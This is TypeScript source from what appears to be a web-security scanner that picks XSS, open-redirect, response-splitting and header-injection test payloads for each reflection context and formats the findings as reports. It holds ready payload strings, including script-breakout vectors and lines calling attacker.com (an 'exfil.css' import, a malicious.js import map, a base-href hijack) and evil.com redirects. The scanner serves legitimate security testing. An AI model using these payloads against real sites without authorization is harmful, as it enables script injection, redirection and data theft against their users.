function redirectAssessment(position: RedirectPosition | undefined, chars: string[]): string {
  return authorityRedirectAssessment(position, chars) ?? pathRedirectAssessment(position, chars);
}

function pathRedirectAssessment(position: RedirectPosition | undefined, chars: string[]): string {
  switch (position) {
    case "path-root":
      return chars.includes(SLASH) || chars.includes(BACKSLASH)
        ? "Open redirect — a leading `/` or `\\` makes a protocol-relative `//host`"
        : "Path manipulation in redirect";
    case "path":
      return "Path manipulation in redirect";
    case "query":
      return "Parameter injection in redirect";
    case "fragment":
      return "Fragment injection in redirect";
    default:
      return "Open redirect";
  }
}

// A stage's verdict on a context it handles: its payload may still be undefined.
interface PayloadMatch {
  payload: string | undefined;
}

function responseSplittingPayload(context: string, chars: string[]): string {
  const lineBreak = chars[0] ?? "%0D%0A";
  if (context.toLowerCase().includes(CONTENT_TYPE_OVERRIDE_MARK)) {
    return `<img src=x onerror=alert(1)>${lineBreak}Content-Type: text/html`;
  }
  return context.toLowerCase().includes(HEADERS_ONLY_MARK)
    ? `${lineBreak}Set-Cookie: injected=1`
    : `${lineBreak}Content-Type: text/html${lineBreak}${lineBreak}<script>alert(1)</script>`;
}

function jsUriPayload(chars: string[]): string {
  const variant = chars.find((char) => SCHEME_VARIANTS.includes(char));
  return variant ? `${variant}alert(1)` : `alert(1)//`;
}

function urlControlPayload(context: string): string | undefined {
  const parsed = parseUrlControlLabel(context);
  if (parsed?.position === "host") {
    return parsed.sink === "script" ? `//2130706433/x.js` : `//2130706433/`;
  }
  return parsed?.position === "path" ? `../../` : undefined;
}

function injectionPayload({
  canonical,
  context,
  chars,
}: ReflectionInput): PayloadMatch | undefined {
  if (
    canonical === CONTEXT.SCRIPT_DATA_BLOCK ||
    canonical === CONTEXT.TAG_NAME ||
    canonical === CONTEXT.ATTRIBUTE_NAME
  ) {
    return { payload: nameOrDataBlockPayload(canonical, chars, context) };
  }
  if (canonical === CONTEXT.RESPONSE_SPLITTING) {
    return { payload: responseSplittingPayload(context, chars) };
  }
  if (canonical === CONTEXT.JS_URI) {
    return { payload: jsUriPayload(chars) };
  }
  if (canonical === CONTEXT.JS_SINK) {
    return { payload: jsSinkPayload(context, chars) };
  }
  return undefined;
}

function templatePayload({ canonical, context }: ReflectionInput): PayloadMatch | undefined {
  if (canonical === CONTEXT.CSTI) {
    return { payload: cstiPayload(context) };
  }
  if (canonical === CONTEXT.SSTI) {
    return { payload: sstiPayload(context) };
  }
  if (canonical === CONTEXT.CONTENT_TYPE) {
    return { payload: contentTypePayload(context) };
  }
  if (canonical === CONTEXT.CONTENT_DISPOSITION) {
    return { payload: dispositionPayload(context) };
  }
  return undefined;
}

function documentTypePayload({ canonical, context }: ReflectionInput): PayloadMatch | undefined {
  if (canonical === CONTEXT.CHARSET_SNIFFING || canonical === CONTEXT.META_TAG) {
    return { payload: charsetMetaPayload(context) };
  }
  if (canonical === CONTEXT.XML || canonical === CONTEXT.EVENT_STREAM) {
    return { payload: xmlSsePayload(context) };
  }
  if (canonical === CONTEXT.JSONP_CALLBACK) {
    return { payload: jsonpPayload(context) };
  }
  if (canonical === CONTEXT.ATTRIBUTE_CONTROL) {
    return { payload: attributeControlPayload(context) };
  }
  if (canonical === CONTEXT.URL_CONTROL) {
    return { payload: urlControlPayload(context) };
  }
  return undefined;
}

function templateLiteralPayload({ chars, isJsResponse }: ReflectionInput): string | undefined {
  if (chars.includes(DOLLAR) && chars.includes(OPEN_BRACE)) {
    return `\${alert(1)}`;
  }
  if (chars.includes(BACKTICK) && hasLtChar(chars) && !isJsResponse) {
    return `\`</script><svg onload=alert(1)>`;
  }
  if (chars.includes(BACKTICK)) {
    return `\`-alert(1)-\``;
  }
  return undefined;
}

function jsInQuotePayload({ context, chars, isJsResponse }: ReflectionInput): string | undefined {
  const hasQuote = hasQuoteChar(chars);
  const canEscapeScript = hasLtChar(chars) && !isJsResponse;
  const quote = breakingQuote(context, chars);
  // "</script>" only escapes an inline <script>; in a standalone JS response it is inert.
  if (hasQuote && canEscapeScript) {
    return `${quote}</script><svg onload=alert(1)>`;
  }
  if (hasQuote) {
    return `${quote}-alert(1)-${quote}`;
  }
  if (canEscapeScript) {
    return `</script><svg onload=alert(1)>`;
  }
  return undefined;
}

function jsPayload({ chars, isJsResponse }: ReflectionInput): string | undefined {
  if (hasLtChar(chars) && !isJsResponse) {
    return `</script><svg onload=alert(1)>`;
  }
  const ended = isJsResponse ? inertEnd(chars) : undefined;
  if (ended) {
    return ended.payload;
  }
  if (isJsResponse) {
    return `;alert(1)//`;
  }
  return undefined;
}

function scriptPayload(input: ReflectionInput): PayloadMatch | undefined {
  const { canonical, chars } = input;
  if (canonical === CONTEXT.JS_TEMPLATE_LITERAL) {
    return { payload: templateLiteralPayload(input) };
  }
  if (canonical === CONTEXT.JS_IN_QUOTE) {
    return { payload: jsInQuotePayload(input) };
  }
  if (canonical === CONTEXT.JS) {
    return { payload: jsPayload(input) };
  }
  if (canonical === CONTEXT.EVENT_HANDLER) {
    return { payload: chars.length > 0 ? `)-alert(1)-(` : undefined };
  }
  if (canonical === CONTEXT.IMPORT_MAP || canonical === CONTEXT.IMPORT_MAP_STRING) {
    return { payload: `https://attacker.com/malicious.js` };
  }
  return undefined;
}

function attributePayload({
  canonical,
  context,
  chars,
}: ReflectionInput): PayloadMatch | undefined {
  if (canonical === CONTEXT.DATA_URI) {
    return { payload: `data:text/html,<script>alert(1)</script>` };
  }
  if (canonical === CONTEXT.ATTRIBUTE_IN_QUOTE) {
    const quote = breakingQuote(context, chars);
    return {
      payload: hasQuoteChar(chars) ? `${quote} onfocus=alert(1) autofocus=${quote}` : undefined,
    };
  }
  if (canonical === CONTEXT.ATTRIBUTE) {
    return { payload: chars.includes(SPACE) ? `x onfocus=alert(1) autofocus` : undefined };
  }
  return undefined;
}

function rawtextPayload(chars: string[]): string | undefined {
  const closingTag = chars.find((char) => /^<\/[a-z]+>$/i.test(char));
  if (closingTag && hasLtChar(chars)) {
    return `${closingTag}<img src=x onerror=alert(1)>`;
  }
  return undefined;
}

function namespacePayload({ canonical, chars }: ReflectionInput): PayloadMatch | undefined {
  const hasLt = hasLtChar(chars);
  if (canonical === CONTEXT.RAWTEXT_ELEMENT) {
    return { payload: rawtextPayload(chars) };
  }
  if (canonical === CONTEXT.SVG_CONTEXT) {
    return { payload: hasLt ? `<animate onbegin=alert(1)>` : undefined };
  }
  if (canonical === CONTEXT.MATH_CONTEXT) {
    return { payload: hasLt ? `</math><img src=x onerror=alert(1)>` : undefined };
  }
  return undefined;
}

function markupPayload({ canonical, chars }: ReflectionInput): PayloadMatch | undefined {
  const hasLt = hasLtChar(chars);
  if (canonical === CONTEXT.HTML_BASE_INJECTION) {
    return { payload: hasLt ? `<base href="https://attacker.com/">` : undefined };
  }
  if (canonical === CONTEXT.HTML) {
    return { payload: hasLt ? `<img src=x onerror=alert(1)>` : undefined };
  }
  return undefined;
}

function styleOrJsonPayload({ canonical, chars }: ReflectionInput): PayloadMatch | undefined {
  if (canonical === CONTEXT.JSON_STRING || canonical === CONTEXT.JSON_STRUCTURE) {
    const canCloseScript = hasLtChar(chars) && chars.includes(SLASH);
    return { payload: canCloseScript ? `</script><svg onload=alert(1)>` : undefined };
  }
  if (canonical === CONTEXT.CSS || canonical === CONTEXT.CSS_IN_QUOTE) {
    return {
      payload: chars.includes(AT_SIGN) ? `@import url(https://attacker.com/exfil.css)` : undefined,
    };
  }
  return undefined;
}

function headerPayload(input: ReflectionInput): PayloadMatch | undefined {
  if (!isHeaderReflection(input)) {
    return undefined;
  }
  const { chars } = input;
  const hdrLower = lowerHeaders(input.headers);
  if (hasRedirectHeader(hdrLower)) {
    return { payload: redirectTestPayload(input.redirectPosition, chars) };
  }
  if (hdrLower.includes(SET_COOKIE_HEADER) && canBreakCookie(chars)) {
    return { payload: `; domain=attacker.com` };
  }
  return { payload: undefined };
}

function generateTestPayload(input: ReflectionInput): string | undefined {
  const stages = [
    injectionPayload,
    templatePayload,
    documentTypePayload,
    scriptPayload,
    attributePayload,
    namespacePayload,
    markupPayload,
    styleOrJsonPayload,
    headerPayload,
  ];
  for (const stage of stages) {
    const match = stage(input);
    if (match) {
      return match.payload;
    }
  }
  return undefined;
}

// A path redirect is proved by a segment that starts "/": the path then starts "//", and a
// redirect that copies it along (an added trailing "/") is protocol-relative.
function pathRedirectNote(param: AnalyzedReflectedParameter): string {
  if (param.source !== "Path" || !param.redirectTest?.startsWith("/")) {
    return "";
  }
  return (
    ": a segment starting `/` makes the path start `//`, and the redirect copies it as a" +
    " protocol-relative URL (the dot percent-encoded: the browser decodes it in the host)"
  );
}

function subdomainTestPayload(chars: string[]): string {
  const breakouts = getSubdomainBreakoutChars(chars);
  if (breakouts.length > 0) {
    return `evil.com${String(breakouts[0])}`;
  }
  return "evil";
}

function userinfoTestPayload(chars: string[]): string | undefined {
  const breakout = getSubdomainBreakoutChars(chars)[0];
  return breakout ? `evil.com${breakout}` : undefined;
}

// The test payload for a value in the scheme or authority of a redirect URL.
function authorityTestPayload(
  position: RedirectPosition | undefined,
  chars: string[],
): PayloadMatch | undefined {
  switch (position) {
    case "full-url":
      return { payload: "https://evil.com/" };
    case "scheme":
      return { payload: "http" };
    case "host":
      return { payload: "evil.com" };
    case HOST_SUFFIX:
      return { payload: ".evil.com" };
    case "subdomain":
      return { payload: subdomainTestPayload(chars) };
    case "userinfo":
      return { payload: userinfoTestPayload(chars) };
    default:
      return undefined;
  }
}

function redirectTestPayload(
  position: RedirectPosition | undefined,
  chars: string[],
): string | undefined {
  const authority = authorityTestPayload(position, chars);
  return authority ? authority.payload : pathTestPayload(position);
}

function pathTestPayload(position: RedirectPosition | undefined): string {
  switch (position) {
    case "path-root":
      return "/evil.com";
    case "path":
      return "../../../evil-page";
    case "query":
      return "&evil=injected";
    case "fragment":
      return "#evil-fragment";
    default:
      return "https://evil.com";
  }
}

const MAX_SNIPPETS = 3;
// Chars of page text kept each side of a reflection in a snippet.
const SNIPPET_RADIUS = 40;

function buildSnippets(
  matches: Array<[number, number]>,
  body: string,
  maxSnippets = MAX_SNIPPETS,
): string[] {
  if (!body) {
    return [];
  }
  const snippets: string[] = [];
  for (const [start, end] of matches.slice(0, maxSnippets)) {
    // An empty match stands for a reflection with no position (an encoded-only echo).
    if (start === end) {
      continue;
    }
    const low = Math.max(0, start - SNIPPET_RADIUS);
    const high = Math.min(body.length, end + SNIPPET_RADIUS);
    const prefix = low > 0 ? "..." : "";
    const suffix = high < body.length ? "..." : "";
    const slice = body.slice(low, high).replace(/\n/g, " ");
    snippets.push(`\`${prefix}${escapeMarkdown(slice)}${suffix}\` (offset ${String(start)})`);
  }
  return snippets;
}

// The severity a request-header finding was capped from (analysis/delivery.ts).
// A paren-free call: an arrow function run by a string conversion, as its toString.
function parenFreeCall(chars: string[], conversion: string): string | undefined {
  const needed = PAREN_FREE_CHARS.filter((char) => char !== SLASH && char !== STAR);
  if (!needed.every((char) => chars.includes(char))) {
    return undefined;
  }
  const gap = chars.includes(SLASH) && chars.includes(STAR) ? "/**/" : " ";
  return (
    `define \`x=x=>{throw${gap}onerror=alert,1}\`, set \`toString=x\`, then run it with ` +
    `\`window+${conversion}\`, closing and reopening the code around the value`
  );
}

// The assessment and test payload for a value trapped in the JS of a handler or javascript:
// URL whose trap breaks: in a string its delimiter, in a // comment a line break. The test
// payload needs "(", else a paren-free call is described when its chars arrive.
interface JsTrapSite {
  trap: JsTrap;
  where: string;
  lineBreak: string;
}

function jsTrapSite(param: AnalyzedReflectedParameter): JsTrapSite | undefined {
  const canonical = toCanonical(param.context);
  const trap = param.jsTrap;
  const isTrappable = canonical === CONTEXT.JS_URI || canonical === CONTEXT.EVENT_HANDLER;
  if (!trap || !isTrappable) {
    return undefined;
  }
  const isJsUri = canonical === CONTEXT.JS_URI;
  return {
    trap,
    where: isJsUri ? "javascript: URL" : "event handler",
    lineBreak: isJsUri ? "%0A" : "&#10;",
  };
}

function jsTrapAssessment({ trap, where }: JsTrapSite): string {
  if (trap === "comment") {
    return `Value sits in a // comment of the JS the ${where} runs; a line break ends it`;
  }
  return (
    `Value sits in a ${trap}-quoted string of the JS the ${where} runs; ` +
    `${formatChar(trap)} ends it`
  );
}

function jsTrapReport(
  param: AnalyzedReflectedParameter,
): { assessment: string; payload?: string } | undefined {
  const site = jsTrapSite(param);
  if (!site) {
    return undefined;
  }
  const { trap } = site;
  const chars = reportedChars(param);
  const isComment = trap === "comment";
  if (!chars.includes(isComment ? "\n" : trap)) {
    return undefined;
  }
  const assessment = jsTrapAssessment(site);
  const lead = isComment ? site.lineBreak : trap;
  if (chars.includes(OPEN_PAREN)) {
    return { assessment, payload: isComment ? `${lead}alert(1)//` : `${lead}-alert(1)-${lead}` };
  }
  return parenFreeTrapReport(assessment, chars, isComment ? "[]" : `${trap}${trap}`);
}

function parenFreeTrapReport(
  assessment: string,
  chars: string[],
  conversion: string,
): { assessment: string } {
  const call = parenFreeCall(chars, conversion);
  const blocked = "`(` `)` are blocked";
  return {
    assessment: call
      ? `${assessment}. ${blocked}, but a call without them works: ${call}`
      : `${assessment}. ${blocked}, and the chars for a call without them did not all arrive`,
  };
}

function uncappedNote(param: AnalyzedReflectedParameter): string {
  return param.uncapped ? ` (${param.uncapped} if an attacker sets it)` : "";
}

function reflectionCount(param: AnalyzedReflectedParameter): number {
  return param.reflectionCount ?? (Array.isArray(param.matches) ? param.matches.length : 0);
}

const VALUE_DISPLAY_MAX = 60;

// A value is shown whenever it is present, the empty string included.
function valueMeta(value: string | null | undefined): string | undefined {
  if (value === null || value === undefined) {
    return undefined;
  }
  return `**Value:** \`${truncate(value, VALUE_DISPLAY_MAX)}\``;
}

function reportHeading(param: AnalyzedReflectedParameter): string {
  const pretty = prettyPrintContext(param.context) ?? param.context;
  const count = reflectionCount(param);
  const meta: string[] = [];
  if (param.source) {
    meta.push(`**Source:** ${param.source === "BodyJsonRaw" ? "Body" : param.source}`);
  }
  const shownValue = valueMeta(param.value);
  if (shownValue) {
    meta.push(shownValue);
  }
  meta.push(param.confirmed ? "**Confirmed**" : "**Unconfirmed**");
  meta.push(`${String(count)} reflection${count === 1 ? "" : "s"}`);
  if (param.gadget) {
    meta.push(`**Gadget:** \`${param.gadget}\``);
  }
  return `### ${param.name} · ${pretty} · ${tierLabel(param.severity)}\n${meta.join(" · ")}\n`;
}

function otherContextsLine(param: AnalyzedReflectedParameter): string {
  if (!param.otherContexts) {
    return "";
  }
  const others = Object.entries(param.otherContexts)
    .filter(([, count]) => count > 0)
    .sort((left, right) => right[1] - left[1])
    .map(([k, count]) => {
      const label = prettyPrintContext(k) ?? k;
      return count > 1 ? `${label} ×${String(count)}` : label;
    })
    .join(", ");
  return others ? `Also in: ${others}\n` : "";
}

function reflectedDetails(param: AnalyzedReflectedParameter): string {
  let out = "";
  if (param.headers?.length) {
    out += `**Headers:** ${param.headers.join(", ")}\n`;
  }
  if (param.serverDecodes) {
    out += serverDecodingLine(param.serverDecodes);
  }
  const shownChars = reportedChars(param);
  if (shownChars.length) {
    out += `\n**Reflected chars:** ${shownChars.map(formatChar).join(" ")}\n`;
  }
  if (param.variants) {
    out += variantsTable(param.variants);
  }
  if (param.refusedForms) {
    out +=
      `\n**Refused forms:** ${String(param.refusedForms)} encoded form` +
      `${param.refusedForms === 1 ? "" : "s"} made the server refuse the value\n`;
  }
  return out;
}

function reflectionInput(param: AnalyzedReflectedParameter): ReflectionInput {
  return {
    context: param.context,
    canonical: toCanonical(param.context) ?? param.context,
    chars: param.aggressive ?? [],
    headers: param.headers,
    redirectPosition: param.redirectPosition,
    isJsResponse: param.isJsResponse,
  };
}

// An escaper that matches only "</script>" lets another close tag through: the payload uses it.
function scriptCloseTag(param: AnalyzedReflectedParameter): string {
  const closeTag = param.variants?.["<"]?.find((variant) =>
    SCRIPT_CLOSE_VIAS.has(variant.via),
  )?.form;
  return closeTag?.startsWith("</") ? closeTag : "</script>";
}

function shownTestPayload(
  param: AnalyzedReflectedParameter,
  trapped: ReturnType<typeof jsTrapReport>,
): string | undefined {
  const payload = trapped
    ? trapped.payload
    : (param.redirectTest ??
      generateTestPayload(reflectionInput(param))?.replace("</script>", scriptCloseTag(param)));
  return (
    payload &&
    caseSafe(inAlternateForms(payload, param.variants), param.serverDecodes, param.context)
  );
}

function assessmentQuote(param: AnalyzedReflectedParameter): string {
  const trapped = jsTrapReport(param);
  const assessment =
    trapped?.assessment ?? generateAssessment(reflectionInput(param)) + pathRedirectNote(param);
  const shownPayload = shownTestPayload(param, trapped);
  const quoteParts = [assessment];
  const lead = param.probedAfterValue ?? "";
  if (shownPayload) {
    quoteParts.push(`Test: \`${lead}${shownPayload}\``);
  }
  return `\n> ${quoteParts.join(". ")}\n`;
}

function corsNote(param: AnalyzedReflectedParameter): string {
  if (param.corsExposure === "credentialed") {
    return (
      `> The browser sent credentials and the server allows them: the echoed origin reads ` +
      `this response as the victim.\n`
    );
  }
  if (param.corsExposure === "credentials-unseen") {
    return (
      `> The server allows credentials but this request sent none: the page may omit them ` +
      `where the endpoint still reads cookies. Check whether a request with cookies returns ` +
      `the victim's data.\n`
    );
  }
  if (param.corsExposure === "private-network") {
    return (
      `> The host is on a private network: any page a victim inside it opens can read ` +
      `what it serves, which an attacker outside cannot fetch directly.\n`
    );
  }
  return "";
}

const RAW_QUERY_CACHE_NOTES: Record<RawQueryCache, string> = {
  unkeyed:
    "The cache ignores the query: a response stored for one query was served for another, " +
    "so a request carrying the payload sets the page every visitor to this path is served.",
  "decoded-key":
    "The cache decodes the query before keying it: a query with a percent-encoded letter " +
    "was served the copy stored for the plain one, so a victim who opens the payload link " +
    "after the attacker sent it raw gets the raw markup.",
  "raw-key":
    "The cache keys the query as sent, so a browser-encoded request never gets the copy " +
    "stored for the raw one here; another cache that decodes or ignores the query would " +
    "serve it.",
};

// A browser percent-encodes " ' < > in a query: only a client that is not a browser sends a
// payload raw, so a victim gets it only through a cache.
function rawQueryCacheNote(
  param: AnalyzedReflectedParameter,
  capabilities: TransportCapabilities,
): string {
  if (!param.rawQueryCache) {
    return "";
  }
  const why = capabilities.sendsRawQueryChars
    ? "so the cache keeps no payload"
    : `${capabilities.name} encodes them`;
  return (
    `> The raw query is echoed undecoded: send the payload unencoded (\`curl --path-as-is\`, ` +
    `Burp). ${RAW_QUERY_CACHE_NOTES[param.rawQueryCache]} Raw chars were not sent (${why}): ` +
    `check that they come back raw.\n`
  );
}

function exploitNotes(
  param: AnalyzedReflectedParameter,
  capabilities: TransportCapabilities,
): string {
  let out = "";
  if (param.probedAfterValue !== undefined) {
    out +=
      `> The server reflects the value only when it starts as the original does: the probes ` +
      `that confirmed it kept \`${param.probedAfterValue}\` in front, and so must a payload.\n`;
  }
  if (param.gadget === "header-source") {
    out +=
      `> A victim's browser does not send a chosen value in this request header: ` +
      `exploiting it needs a cache or another way to set the header${uncappedNote(param)}.\n`;
  }
  out += rawQueryCacheNote(param, capabilities);
  if (param.gadget === "cache-poison-candidate" && !param.rawQueryCache) {
    const from = param.source === "Cookie" ? "a cookie" : "a request header";
    out +=
      `> The response is cacheable and the value comes from ${from} not listed in \`Vary\`: ` +
      `if the cache key ignores it, one request serves the reflection to every visitor` +
      `${uncappedNote(param)}.\n`;
  }
  out += corsNote(param);
  if (param.gadget === "unverified-jwt") {
    out +=
      `> A claim changed without re-signing the token was reflected: the server does not ` +
      `verify the JWT's signature.\n`;
  }
  return out;
}

// A finding with its own probe evidence was found in another response: its matches do not
// index this body.
function snippetsSection(param: AnalyzedReflectedParameter, responseBody?: string): string {
  const canonical = toCanonical(param.context) ?? param.context;
  if (
    !responseBody ||
    param.evidence ||
    canonical === CONTEXT.RESPONSE_HEADER ||
    canonical === CONTEXT.SSTI
  ) {
    return "";
  }
  const snippets = buildSnippets(param.matches, responseBody);
  if (!snippets.length) {
    return "";
  }
  const numbered = snippets.map((snippet, index) => `${String(index + 1)}. ${snippet}\n`);
  return "\n**Snippets:**\n" + numbered.join("");
}

function evidenceSection(param: AnalyzedReflectedParameter, responseBody?: string): string {
  let out = "";
  if (param.cspBypassFor?.length) {
    out += `\n**Allowed by script-src on:** ${param.cspBypassFor.join(", ")}\n`;
  }
  if (param.evidence) {
    out += `\n**Probe response:** \`${escapeMarkdown(param.evidence)}\`\n`;
  }
  return out + snippetsSection(param, responseBody);
}

/** One reflection's report section; its advice follows what the transport can send. */
export function generateReport(
  param: AnalyzedReflectedParameter,
  responseBody?: string,
  capabilities: TransportCapabilities = CAIDO_CAPABILITIES,
): string {
  return (
    reportHeading(param) +
    otherContextsLine(param) +
    reflectedDetails(param) +
    assessmentQuote(param) +
    exploitNotes(param, capabilities) +
    evidenceSection(param, responseBody)
  );
}

export function buildRequestContextLine(ctx: RequestContext): string {
  const parts = [`\`${ctx.method}\``, `\`${ctx.url}\``, `\`${String(ctx.statusCode)}\``];
  if (ctx.contentType) {
    const [mimeType = ""] = ctx.contentType.split(";");
    parts.push(`\`${mimeType.trim()}\``);
  }
  if (!ctx.csp) {
    parts.push("No CSP");
  }
  if (!ctx.xcto) {
    parts.push("No X-Content-Type-Options");
  }
  return parts.join(" · ");
}

function decodeEvidence(enc: string): string | undefined {
  const urlHex = /^%([0-9a-f]{2})$/i.exec(enc)?.[1];
  if (urlHex) {
    return String.fromCharCode(parseInt(urlHex, 16));
  }
  const uniHex = /^\\u([0-9a-f]{4})$/i.exec(enc)?.[1];
  if (uniHex) {
    return String.fromCharCode(parseInt(uniHex, 16));
  }
  const entityMap: Record<string, string> = {
    "&lt;": "<",
    "&gt;": ">",
    "&amp;": "&",
    "&quot;": '"',
    "&#39;": "'",
  };
  if (entityMap[enc]) {
    return entityMap[enc];
  }
  return undefined;
}

export function buildEncodedSignalsSection(
  encodedSignals: EncodedSignalEntry[] | undefined,
): string {
  if (!encodedSignals?.length) {
    return "";
  }
  const merged = mergeEncodedSignals(encodedSignals);
  let out = "#### Encoded reflections (informational)\n";
  for (const { name, contexts, evidence, count } of merged.values()) {
    const prettyContexts = Array.from(contexts)
      .map((ctx) => prettyPrintContext(ctx) ?? ctx)
      .join(", ");
    const pairs = Array.from(evidence)
      .map((sample) => {
        const decoded = decodeEvidence(sample);
        return decoded ? `\`${sample}\`→\`${decoded}\`` : `\`${sample}\``;
      })
      .join(", ");
    out += `- **${name}** → ${prettyContexts} (≈${String(count)} matches · ${pairs})\n`;
  }
  return out;
}

// The chars a finding lists. "" is the probe that only checks the value reflects, not a char.
function reportedChars(param: AnalyzedReflectedParameter): string[] {
  return (param.aggressive ?? []).filter((char) => char.length > 0);
}

export function buildStructuredDataBlock(params: AnalyzedReflectedParameter[]): string {
  const data = params.map((reflected) => ({
    param: reflected.name,
    source: reflected.source === "BodyJsonRaw" ? "Body" : (reflected.source ?? "URL"),
    context: reflected.context,
    severity: reflected.severity,
    confirmed: reflected.confirmed,
    chars: reportedChars(reflected),
    reflections: reflectionCount(reflected),
    gadget: !!reflected.gadget,
    ...(reflected.gadget ? { gadgetType: reflected.gadget } : {}),
    ...(reflected.variants ? { variants: reflected.variants } : {}),
    ...(reflected.cspBypassFor ? { cspBypassFor: reflected.cspBypassFor } : {}),
    ...(reflected.serverDecodes ? { serverDecodes: reflected.serverDecodes } : {}),
    ...(reflected.rawQueryCache ? { rawQueryCache: reflected.rawQueryCache } : {}),
  }));
  return `<!-- REFLECTOR_DATA\n${JSON.stringify(data)}\n-->`;
}

function isOpenRedirectPosition(pos: RedirectPosition | undefined): boolean {
  return (
    pos === "full-url" ||
    pos === "host" ||
    pos === HOST_SUFFIX ||
    pos === "scheme" ||
    pos === "subdomain"
  );
}

function isOpenRedirect(names: Set<string>, pos: RedirectPosition | undefined): boolean {
  const isRedirect = names.has(LOCATION_HEADER) || names.has(REFRESH_HEADER);
  return isRedirect && isOpenRedirectPosition(pos);
}

function canInjectCsp(chars: string[]): boolean {
  return chars.includes(SEMICOLON) || chars.includes(SINGLE_QUOTE) || chars.includes(STAR);
}

function headerVulnLabel(param: AnalyzedReflectedParameter): string | undefined {
  const names = new Set(lowerHeaders(param.headers));
  if (isOpenRedirect(names, param.redirectPosition)) {
    return "Open Redirect";
  }
  const chars = param.aggressive ?? [];
  if (names.has(SET_COOKIE_HEADER) && chars.includes(SEMICOLON)) {
    return "Cookie Injection";
  }
  if (names.has(CSP_HEADER) && canInjectCsp(chars)) {
    return "CSP Injection";
  }
  if (names.has(ACAO_HEADER)) {
    return "CORS Misconfiguration";
  }
  return undefined;
}

function headerContextLabel(param: AnalyzedReflectedParameter): string {
  const canonical = toCanonical(param.context) ?? param.context;
  if (canonical !== CONTEXT.RESPONSE_HEADER || !param.headers?.length) {
    return prettyPrintContext(param.context) ?? param.context;
  }
  const headerList = param.headers.slice(0, 2).join(", ");
  const extra = param.headers.length > 2 ? ` +${String(param.headers.length - 2)}` : "";
  return `${headerList}${extra} Header`;
}

export function buildFindingTitle(
  params: AnalyzedReflectedParameter[],
  hasLiteral: boolean,
): string {
  const sorted = [...params].sort(
    (left, right) => SEVERITY_ORDER[left.severity] - SEVERITY_ORDER[right.severity],
  );
  const [top] = sorted;
  if (top === undefined) {
    return "Encoded reflections (informational)";
  }
  const topTier = top.severity;

  const confirmed = sorted.filter((param) => param.confirmed);
  const display = confirmed.length ? confirmed : sorted;
  const names = display.slice(0, 2).map((param) => `"${param.name}"`);
  const contexts = [...new Set(display.slice(0, 2).map((param) => headerContextLabel(param)))];

  const vuln = display
    .slice(0, 2)
    .map((param) => headerVulnLabel(param))
    .find((label) => label !== undefined);
  const gadget = display.slice(0, 2).find((param) => param.gadget)?.gadget;

  const prefix = hasLiteral ? "Reflected" : "Encoded reflections";
  let suffix = "";
  if (vuln) {
    suffix = ` — ${vuln}`;
  } else if (gadget) {
    suffix = ` — Gadget (${gadget})`;
  }
  return `${prefix}: (${tierLabel(topTier)}) ${names.join(", ")} in ${contexts.join(", ")}${suffix}`;
}
